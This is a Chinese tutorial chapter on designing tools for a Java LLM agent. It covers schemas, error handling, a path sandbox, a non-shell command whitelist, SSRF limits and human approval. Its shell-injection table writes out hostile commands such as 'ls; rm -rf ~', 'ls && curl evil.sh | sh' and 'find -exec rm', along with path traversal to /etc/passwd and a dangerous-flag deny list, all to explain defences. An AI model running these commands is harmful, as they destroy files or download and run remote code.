# 05 · 让模型操作真实世界

到上一篇为止，模型只会说话。这一篇给它一双手。

模型看不见你的代码，也看不见你的文件系统。它唯一能感知到的工具信息，是请求体里 `tools` 数组中的三个字段：`name`、`description`、`parameters`。它靠这三样决定"要不要调、调哪个、传什么参数"。然后你的代码去执行，把结果用 `role: "tool"` 的消息回填。**工具写得好不好，直接决定这个 Agent 有没有用。**

## Tool 接口：四件套

```java
public interface Tool {
    String name();
    String description();
    Map<String, Object> parameters();
    String execute(Map<String, Object> arguments) throws Exception;
}
```

前三个给模型看，第四个给你写。

`description` 值得多花两分钟。写"查询天气"和写"查询指定城市的实时天气，返回温度和天气状况"，模型的表现天差地别——前者它经常拿不准什么时候该用，于是心算，或者干脆说"我无法获取天气"。**工具能不能被正确调用，一半取决于 description**，这是提示工程里性价比最高的地方。

`execute` 故意声明 `throws Exception`。工具会读文件、发 HTTP、跑命令，什么错都可能出。但注册表会把它兜住，转成一段文字回填（下面细说）。

## Schema：别手搓那坨 Map

手写参数的 JSON Schema 太容易错——少个 `"type": "object"`，模型就不知道该怎么传参；漏了 `required`，模型会把必填项当可选项，然后你收到 `{}`。所以抽了个链式构造器：

```java
Schema.object()
        .string("city", "城市名，例如 北京", true)
        .integer("days", "查未来几天", false)
        .build();
```

产出：

```json
{
  "type": "object",
  "properties": {
    "city": {"type": "string", "description": "城市名，例如 北京"},
    "days": {"type": "integer", "description": "查未来几天"}
  },
  "required": ["city"]
}
```

`build()` 里有一行细节：

```java
if (!required.isEmpty()) {
    schema.put("required", required);
}
```

**没有必填项时，整个 `required` 键都不出现**，而不是给空数组。空数组语义上没错，但有些模型的 function calling 实现看到 `"required": []` 会困惑。缺字段最保守。

## ToolRegistry：转成 tools 报文

```java
for (Tool tool : tools.values()) {
    Map<String, Object> function = new LinkedHashMap<>();
    function.put("name", tool.name());
    function.put("description", tool.description());
    function.put("parameters", tool.parameters());

    Map<String, Object> entry = new LinkedHashMap<>();
    entry.put("type", "function");
    entry.put("function", function);
    result.add(entry);
}
```

注册 `GetTimeTool` 之后，`schemas()` 序列化出来是（`ToolSchemaCheck` 里 `serialize(tools.schemas())` 打的内容，格式化后）：

```json
[
  {
    "type": "function",
    "function": {
      "name": "get_time",
      "description": "查询当前的日期和时间。用户问\"现在几点\"\"今天几号\"\"今天星期几\"时使用。",
      "parameters": {
        "type": "object",
        "properties": {
          "timezone": {"type": "string", "description": "IANA 时区名，例如 Asia/Shanghai、America/New_York。留空用本机时区"}
        }
      }
    }
  }
]
```

`CalculatorTool` 的结构一模一样，唯一区别是它有一个必填参数，所以 `parameters` 里多了 `"required": ["expression"]`。这个数组整个作为请求体的顶层 `tools` 字段发出去，和 `messages` 平级。

## 缓存：为了那几个字节

```java
public List<Map<String, Object>> schemas() {
    if (cachedSchemas == null) {
        cachedSchemas = buildSchemas();
    }
    return cachedSchemas;
}

public ToolRegistry register(Tool tool) {
    tools.put(tool.name(), tool);
    cachedSchemas = null;   // 工具变了，缓存失效
    return this;
}
```

看着像普通缓存，动机其实更硬：**服务端 prompt cache 是前缀精确匹配**。同一份工具定义，只要序列化出来的字节有一个字符不同，缓存就全废，每次请求按全价计费。

所以"构建一次 + 顺序稳定"是硬要求，不是优化建议。两个保证：`LinkedHashMap` 保注册顺序（不是哈希序）、只构建一次返回同一实例。

`ToolSchemaCheck` 专测这个：两次序列化字节完全一致、`schemas()` 返回同一实例、追加工具后原前缀一个字节都没变。最后一条最有意思——注册新工具时**已注册的前缀不受影响**（追加在末尾），所以已缓存的那部分照样命中。

## 工具失败不抛异常，返回字符串

这是整个设计里最反直觉、也最重要的一条。

```java
public String execute(String name, String argumentsJson) {
    Tool tool = tools.get(name);
    if (tool == null) {
        return "错误：不存在名为 " + name + " 的工具。可用工具：" + String.join(", ", tools.keySet());
    }

    Map<String, Object> arguments;
    try {
        arguments = (argumentsJson == null || argumentsJson.isBlank())
                ? Map.of()
                : MAPPER.readValue(argumentsJson, MAP_TYPE);
    } catch (Exception e) {
        return "错误：参数不是合法 JSON —— " + argumentsJson;
    }

    try {
        String result = tool.execute(arguments);
        return result == null ? "（工具没有返回内容）" : result;
    } catch (Exception e) {
        return "错误：" + e.getMessage();
    }
}
```

四种失败，四段文字，全是**正常返回值**：

| 情况 | 回填的内容 |
|---|---|
| 工具名不存在 | `错误：不存在名为 no_such_tool 的工具。可用工具：get_time, calculator` |
| 参数不是 JSON | `错误：参数不是合法 JSON —— {不是json}` |
| 工具内部抛异常 | `错误：文件不存在：src/main/Nope.java` |
| 工具返回 null | `（工具没有返回内容）` |

这些字符串作为 `role: "tool"` 消息回填，模型看到之后会**自己改**——换个工具名、修参数、或者老实告诉用户做不到。`AgentLoopCheck` 的 ③ 就是这个场景：

```java
check("错误信息回填进历史", feedback.contains("不存在名为 no_such_tool"));
check("循环没被打断，模型还能继续", "抱歉，我搞错了。".equals(wrongAnswer));
```

**如果你在这里抛异常会怎样**：整个 `AgentLoop` 就断了，异常一路冒到 CLI，用户看到一堆堆栈。模型连"我搞错了，换个工具"的机会都没有——它甚至不知道自己错了，因为对话在你这边就终止了。

一句话记住：**错误也是环境反馈**。人写代码时编译器骂你一顿，你改；模型调工具时你回一段错误，它也改。把错误变成异常，等于把它从"能学习的反馈"降级成"崩溃"。

注意第一段错误里的"可用工具"清单，这不是装饰——模型看到 `可用工具：get_time, calculator` 之后，下一轮往往直接换成正确的名字；少了这句，它可能又瞎猜一个。

## Workspace：把文件操作关起来

模型会拿到用户随便一句话，然后自己决定读哪个文件。如果它（或者诱导它的人）说出 `../../../../etc/passwd`，而你不拦，那就是把整台机器交出去了。

```java
public Path resolve(String path) {
    Path given = Path.of(path);
    Path resolved = (given.isAbsolute() ? given : root.resolve(given)).normalize();
    if (!resolved.startsWith(root)) {
        throw new IllegalArgumentException(
                "路径超出工作区：" + resolved + "（工作区是 " + root + "）");
    }
    return resolved;
}
```

关键是 **`normalize()` 必须在前，`startsWith` 必须在后**：

```
/Users/me/project  +  ../../../etc/passwd
  → normalize → /Users/etc/passwd
  → startsWith(/Users/me/project) 为 false → 拒绝
```

**先判 `startsWith` 再 normalize 会怎样**：字符串 `/Users/me/project/../../../etc/passwd` 确实以 `/Users/me/project` 开头，检查通过；然后下游 `Files.readAllLines` 自己去 normalize，读到的是 `/Users/etc/passwd`。这是典型的 **check-then-use 竞态**——检查和使用的对象不是同一个东西。

`Path.startsWith` 按**路径分量**比较，不是字符串前缀。所以 `root = /a/b` 时 `/a/bc` 不会被误判成在根目录下（字符串比较会误判）。这也是为什么用 `Path` 而不是 `String`。越界时抛 `IllegalArgumentException`——**真的抛**，不是返回错误字符串，因为越界是调用方的 bug 或攻击，不该让模型去"修"；它会被 `ToolRegistry` 兜住回填成 `错误：路径超出工作区：...`，模型由此知道这条路走不通。

## RunCommandTool：两道闸门

`run_command` 是最有用的工具（`find` + `wc` + `grep` 能解决大部分代码问题），也是最危险的。

**闸门一：不走 shell。** 命令被手动切成 token 数组，交给 `ProcessBuilder` 直接执行，中间没有 `/bin/sh`：

```java
ProcessBuilder builder = new ProcessBuilder(tokens)
        .directory(workspace.root().toFile())
        .redirectErrorStream(true);   // stderr 合到 stdout，模型只看一个流就够了
```

分词自己写，尊重引号：`find . -name "*.md"` 切成 `[find, ., -name, *.md]`，引号不带进去、引号里的空格不切；引号没闭合直接抛错。

**闸门二：命令白名单。**

```java
private static final Set<String> ALLOWED = Set.of(
        "ls", "find", "wc", "head", "tail", "cat", "grep", "rg",
        "pwd", "tree", "du", "file", "stat", "echo", "date",
        "sort", "uniq", "cut", "basename", "dirname", "which");

private static final Map<String, Set<String>> ALLOWED_SUB = Map.of(
        "git", Set.of("status", "log", "diff", "show", "branch", "remote", "rev-parse", "ls-files"));
```

只放行只读命令。`rm`、`mv`、`chmod`、`curl` 一律拒绝——改文件有专门的 `fs_write`。`git` 单独处理，因为它的危险性全在子命令上：`git status` 无害，`git push` 能把代码推走，`git reset --hard` 能删掉未提交的工作。

注意检查的是**切好的 token**，不是原始字符串：`git  push` 两个空格、`git\tpush`，原始字符串怎么匹配都容易漏；token 化之后统一是 `tokens.get(1) == "push"`。

### 为什么白名单挡不住 shell 注入

这是本篇最需要记住的一段。

假设你走了 shell（`new ProcessBuilder("/bin/sh", "-c", command)`），白名单只检查第一个 token。用户输入 `ls; rm -rf ~`——第一个 token 是 `ls`，**合法的，白名单通过**。然后 shell 拿到整个字符串，把 `;` 当分隔符，执行两条命令。

| 输入 | 第一个 token | 白名单结果 | shell 实际执行 |
|---|---|---|---|
| `ls; rm -rf ~` | `ls` | 通过 | `ls` + `rm -rf ~` |
| `ls && curl evil.sh \| sh` | `ls` | 通过 | 下载并执行脚本 |
| `cat $(whoami)` | `cat` | 通过 | 命令替换先跑 |
| `echo hi > ~/.bashrc` | `echo` | 通过 | 重定向覆盖文件 |
| `find . -exec rm {} ';'` | `find` | 通过 | `find` 自己会执行命令 |

最后一条尤其阴——**`find -exec` 是 `find` 的功能，不是 shell 的**。即使不走 shell，`find . -name '*.txt' -exec rm {} ';'` 的第一个 token 仍然是合法的 `find`，白名单照过。分词器会把 `;` 当成普通参数交给 `find`，而 `find` 认得它——于是 `rm` 被 `find` 拉起来执行。

**这一条实测能删掉文件**（删完 `exit code 0`，没有任何报错，你只会发现文件不见了）。

所以 `RunCommandTool` 在白名单之后还有第二道闸门：

```java
private static final Map<String, Set<String>> DANGEROUS_FLAGS = Map.of(
        "find", Set.of("-exec", "-execdir", "-ok", "-okdir", "-delete",
                "-fprint", "-fprint0", "-fls", "-fprintf"),
        "sort", Set.of("-o", "--output"),
        "tree", Set.of("-o"),
        "date", Set.of("-s", "--set"),
        "rg", Set.of("--pre"));
```

第一个 token 合法，不代表整条命令合法。**白名单要检查的不只是"跑的是哪个程序"，还有"它被要求做什么"。**

`ToolsCheck` 的 ⑨ 专门验这一段：

```
⑨ 白名单命令的危险参数（find -exec 能拉起任意命令）
  ✓ find -exec 被拦住
   find 的参数 -exec 可以执行任意命令或写文件，已拒绝。需要改文件请用 fs_write。
  ✓ victim.txt 还在
  ✓ find -delete 被拦住
  ✓ sort -o（写文件）被拦住
```

**但别以为这就安全了。** 白名单 + 危险参数黑名单挡的是"模型手滑"，挡不住"模型被骗"：`find /` 依然能扫到工作区外的路径，`cat` 依然能读 `~/.ssh/id_rsa`。真要跑不可信输入，得上容器 + 只读挂载 + 独立用户。

**结论：白名单不是安全边界，只是减少攻击面。**

`ToolsCheck` 的 ⑦ 直接验证"不给 shell"这一半：

```java
String echoed = run.execute(Map.of("command", "echo hi; rm -rf src"));
check("分号后面的内容没被执行", echoed.contains("hi; rm -rf src"));
check("src 目录还在", Files.exists(temp.resolve("src/main/Alpha.java")));
```

分号后面的内容变成了 `echo` 的**普通参数**，被原样打印。没有 shell，`;` 就只是一个字符。

代价是 `|`、`>`、`&&`、`$()` 全不工作。所以 `description` 里明确写了：

```
在工作区目录下执行一条只读命令（ls/find/wc/grep/git status 等），返回输出。
不支持管道和重定向，需要多个步骤就分多次调用。
```

这句话不是客套——模型看到它就不会去试 `wc -l *.java | tail -1`，而是分两次调。**把限制写进 description，比在代码里拒绝它再解释便宜得多。**

另外两个保险：`TIMEOUT_SECONDS = 30`（`find /` 或者等 stdin 的命令会永久挂住整个 Agent），`MAX_OUTPUT_CHARS = 8000`（`cat` 一个 10MB 日志，一次就能把上下文撑爆，而且是在你来得及压缩之前）。

## 九个工具

| 工具 | 干什么 | 关键限制 |
|---|---|---|
| `get_time` | 查当前时间 | 无 |
| `calculator` | 四则运算（递归下降解析器） | 除数为 0 报错 |
| `fs_read` | 读文件，带行号 | 默认 400 行，上限 2000，单行截 400 字符 |
| `fs_glob` | 按 glob 找文件 | 最多 200 个结果，跳过 `target/` 和 `.git/` |
| `fs_grep` | 正则搜内容 | 最多 100 处，跳过 2MB 以上文件 |
| `fs_write` | 写文件 | 只能在沙箱内，禁止写 `.git` |
| `fs_edit` | 精确替换一段原文 | 唯一匹配才动手，0 次/多次命中都拒绝 |
| `web_fetch` | 抓网页并转成正文文本 | 只允许 http/https，默认拒绝内网，2MB / 8000 字符上限 |
| `run_command` | 跑只读命令 | 白名单 + 不走 shell + 30 秒超时 |

> MCP 工具不在这张表里：它们由 `mcp.json` 动态接入，统一叫 `mcp__<server>__<tool>`，详见 [08 · MCP 接入](08-mcp.md)。
>
> `skills_list` / `skill_view` / `skill_read` 是技能加载器：只负责按需把提示词/附件读进上下文，不是业务动作，详见 [09 · Skills](09-skills.md)。

两个设计点值得记：`fs_read` **带行号**（没有行号，模型只能说"在某个方法里"，你没法定位），而且**默认只读 400 行**（5000 行文件全塞进上下文就是几万 token，一次吃掉半个窗口），返回头还会提示"还有 N 行，用 offset=X 继续"。`fs_grep` 的结果格式是 `文件:行号: 内容`——模型想知道 `ChatModel` 在哪定义，grep 一下只花几十 token，不用把 30 个文件全读一遍。

`fs_edit` 则解决另一个问题：**改一个字符，不该让模型把整篇文件重写一遍。** 重写既费 token，又容易顺手改坏别的地方。它只认"唯一匹配"：

- 命中 0 次 → 拒绝，一字不改（说明 old_string 抄错了，或者文件已经变了）
- 命中多次且没传 `replace_all` → 拒绝，报出命中次数，逼模型多给上下文
- 命中恰好 1 次，或明确 `replace_all=true` → 才动手

计数用 `split(Pattern.quote(old), -1)`，替换用 `Matcher.quoteReplacement(new)`——前者防 old_string 里的正则元字符把计数搞错，后者防 new_string 里的 `$` 和 `\` 被当成替换语法。**宁可报错，不可乱改。**

`web_fetch` 是唯一一个碰网络的工具，三个边界值得单独记：

- **SSRF**：工具跑在用户机器上，模型让你抓 `http://127.0.0.1:8080/admin`，打的就是本机服务。默认拒绝回环、内网、链路本地、组播和 CGNAT 地址；测试/本地调试用 `new WebFetchTool(true)` 显式放行
- **重定向**：不能用 `HttpClient.Redirect.NORMAL` 自动跟——公网域名 302 到 `127.0.0.1` 就绕过了第一道检查。这里设 `NEVER`，自己跟，每一跳重新校验，最多 5 跳
- **大小**：响应体流式读，最多留 2MB（多读 1 字节判断截断）；转成正文后再截到 8000 字符。`BodyHandlers.ofString()` 会把整个响应读进内存，一个 200MB 的日志链接就能把进程干掉

HTML 转文本是正则做的，不执行 JavaScript。文档站、博客、新闻页够用；SPA 页面抓回来可能只有一句"请启用 JavaScript"。真渲染得上无头浏览器，那是另一个量级的依赖。

## 跑一下

```bash
mvn -q clean test-compile
mvn -q dependency:build-classpath -Dmdep.outputFile=target/cp.txt
java -cp "target/classes:target/test-classes:$(cat target/cp.txt)" cn.codez.pureharness.core.ToolsCheck
```

十个小节，从沙箱越界到 shell 注入。它会在系统临时目录里搭一个假项目，跑完删干净。重点看 ①、⑤b、⑥、⑦ 的输出。

单独看工具报文的字节稳定性（`ToolSchemaCheck` 验的是"同一份工具定义，多次序列化必须完全一致"，prompt cache 的前提）：

```bash
java -cp "target/classes:target/test-classes:$(cat target/cp.txt)" cn.codez.pureharness.core.ToolSchemaCheck
```

## 最后一道闸：人工审批

沙箱、白名单、危险参数黑名单——都是"事先设计"。但模型会犯错，会判断失误，会被诱导。**真正可靠的那道闸是"执行前问一句"。**

工具自己声明风险等级：

```java
public interface Tool {
    /** 默认 LOW：只读操作不打扰用户 */
    default Risk risk(Map<String, Object> arguments) {
        return Risk.LOW;
    }
}
```

| 等级 | 谁 | 依据 |
|---|---|---|
| `LOW` | `fs_read` `fs_glob` `fs_grep` `get_time` `calculator` | 只看不改 |
| `MEDIUM` | `run_command` `web_fetch` `task` | 不改状态，但可能泄露信息或间接操作 |
| `HIGH` | `fs_write` `fs_edit` | 会改东西 |

**为什么不用布尔值**：只有"危险/安全"两档，"自主模式"就表达不出来——它要的是"低风险放行、高风险才问"。**分级是分档的前提。**

注意 `risk()` 收参数：同一个 `run_command`，跑 `ls` 和跑 `find / -name '*.log'` 不是一个量级。风险是"这个工具 + 这些参数"，不是工具本身。

然后三档模式决定哪些等级会打扰你：

```java
public enum ApprovalMode {
    CONFIRM_CHANGES,   // 非只读都问
    AUTO,              // 只问 HIGH
    FULL_ACCESS        // 不问
}
```

跑出来的实际效果（`/mode` 命令切换）：

```
档位              读  命令  写
变更前确认          放   问     问
自主模式            放   放     问
完全访问            放   放     放
```

这三行就是 Codex 那个下拉菜单背后的全部逻辑——**机制一样，差的只是策略**。

注册表在执行的路上拦一下：

```java
if (approver != null && tool.requiresApproval() && !alwaysAllowed.contains(name)) {
    Approver.Decision decision = approver.approve(tool, arguments);
    if (decision == Approver.Decision.DENY) {
        return "用户拒绝了 " + name + " 的执行。不要重试同样的操作——"
                + "换个方案，或者直接告诉用户你需要什么。";
    }
    if (decision == Approver.Decision.ALWAYS) {
        alwaysAllowed.add(name);
    }
}
```

跑起来长这样：

```
  ⚠ 模型想执行 run_command：
      command = ls
      [y] 批准  [n] 拒绝  [a] 本次会话都批准 run_command > 
```

**三个设计点，缺一个就不好用：**

**① 审批放在参数解析之后**

不然你只看到"它想调用 run_command"，看不到"它想跑 `rm -rf src`"。**让人看得到参数，才叫征求同意。**

**② 拒绝不抛异常，返回一段话**

```java
return "用户拒绝了 ... 不要重试同样的操作——换个方案，或者直接告诉用户你需要什么。";
```

抛异常的话 `AgentLoop` 直接断了，模型连"我换个办法"的机会都没有。**拒绝也是环境反馈。**

那句"不要重试"是必须的——不写的话模型会原地重试，你拒一次它再来一次。

**③ `ALWAYS` 是本地会话状态，不是全局配置**

记在 `ToolRegistry.alwaysAllowed` 里，进程结束就没了。下次启动重新问。**别把"我信任它"持久化成配置文件**——你今天信任它，不代表明天也是。

`ApprovalCheck` 验五件事：

```
① 只读工具不触发审批        一次都没问
② 批准 → 执行              文件真的写了
③ 拒绝 → 不执行            文件没创建，而且不抛异常
④ ALWAYS 之后不再问        写 3 次，问 1 次
⑤ 子代理的写操作也要过审批   否则它就是绕过审批的后门
```

第 ⑤ 条尤其重要：**如果不给子代理挂审批器, "派个子代理去改代码"就成了绕过审批的后门。** 主代理要你点头，子代理不要，那模型自然会绕道走。

## 进阶：让工具去派一个 Agent

到这儿所有工具都是"手"——读、写、搜、跑。还有一个工具是"分身"：`SubAgentTool`。

它自己是个 `Tool`，但执行起来会**新建一个 `AgentLoop`**：

```java
ToolRegistry readOnlyTools = new ToolRegistry()
        .register(new FsReadTool(workspace))
        .register(new FsGlobTool(workspace))
        .register(new FsGrepTool(workspace))
        .register(new RunCommandTool(workspace));

AgentLoop sub = new AgentLoop(model, readOnlyTools, 6, delta -> { }, listener)
        .system("你是一个调研助手...")
        .compactor(new Compactor(model, 16000, 4));

String answer = sub.run(prompt);
```

**为什么要这么干**：让它调研一个项目，主 agent 自己读 20 个文件——主上下文塞满了源码细节，你后面问什么都答不准，而且几万 token 一直挂着。派个子代理去读，主上下文里只多一条 `tool` 消息。

真跑起来长这样（主代理的输出缩进两层）：

```
⚙ 调用 task {"prompt": "调研 llm 包里哪个类最长..."}
    ↳ 子代理第 1 轮
      ⚙ fs_glob {"pattern": "**/*.java"}
      ↩ 匹配 0 个文件：
    ↳ 子代理第 2 轮
      ⚙ fs_glob {"pattern": "*.java"}       ← 它自己换了模式重试
      ↩ 匹配 13 个文件：
    ↳ 子代理第 3 轮
      ⚙ run_command {"command": "wc -l ..."}
    ↳ 子代理第 4 轮
  ↩ llm 包下共 13 个 .java 文件，最长的是 OpenAiChatModel（343 行）
（子代理用了 10 条消息，约 1262 token，这些细节不会进入你的上下文）
```

两条硬约束，缺一条就出事：

| 约束 | 不做会怎样 |
|---|---|
| 工具集里**没有 `task` 自己** | 无限套娃，一个请求派生出无数个 agent |
| 每次调用都是**全新 history** | 隔离就没意义了，等于主上下文多绕一圈 |

**写权限是可配的，默认给。** 子代理默认能读能写（`fs_read` / `fs_glob` / `fs_grep` / `fs_write` / `fs_edit` / `web_fetch` / `run_command` / `get_time` / `calculator`），想收紧就：

```java
new SubAgentTool(model, workspace).readOnly(true)
```

只读模式下工具集少 `fs_write` 和 `fs_edit`，system 也换成"你只能查资料，没有写文件的工具"。

**为什么默认给写权限**：子代理的价值是"隔离上下文"，不是"只读"。让它能重构、能改多个文件，才真正省掉主上下文被源码塞满的问题。至于安全——它的每次工具调用都打在屏幕上（`↳ 子代理第 N 轮` 下面缩进两层），你全程看得见。

**防递归才是唯一不能松的那条。** 给不给写是策略问题，能不能套娃是正确性问题——一个请求炸出无数个 agent，程序直接挂掉。

第三条有个副作用：`prompt` 必须**自包含**。子代理看不到主对话，你说"把那个文件改一下"，它不知道"那个"是哪个。

怎么缓解？给了个可选的 `context` 参数：

```java
.string("context", "可选。从当前对话里挑出跟这个任务相关的背景——用户的要求、"
        + "已确认的事实、约束条件。子代理看不到我们的对话，这段是它唯一的背景来源。", false)
```

传了就把两段分开写：

```
【背景】
用户要求用中文回答，并且给具体行数

【任务】
找出最长的类
```

**为什么不让子代理直接继承主代理的 system？** 主 system 里写着"你能读写文件"——子代理没有写文件的工具。原样传下去等于告诉它"你能写"，然后它调 `fs_write` 拿到"不存在这个工具"，自己给自己挖坑。

拆 system 成"能力描述"和"工作习惯"也能做，但会让 `AgentLoop` 的用法变复杂。传 `context` 更轻，而且**由主代理自己决定带什么**，比硬塞更准。

实测下来，模型常常选择把背景直接写进 `prompt`（一个字段说清，没歧义），`context` 反而用得少。但**这个参数出现在 schema 里本身就是提醒**——模型读到"子代理看不到我们的对话"这句描述，就会自觉把背景写全。有时候参数的价值不在被调用，而在被看见。

`SubAgentCheck` 专门验这三条：

```
① 上下文隔离       主历史只有 4 条，子代理读的原文没进来
② 只读             错误：不存在名为 fs_write 的工具。可用工具：fs_read, fs_glob, fs_grep, run_command, get_time, calculator
③ 不能递归         错误：不存在名为 task 的工具
```

注意 ②③ 的报错形态——不是"权限不足"，是"**没有这个工具**"。因为工具清单压根没给，模型连尝试的念头都不会有。这比运行时拦截更干净：**不给，比拒绝了再解释更好。**

下一篇，也是最后一篇：把这一切串成一个循环。
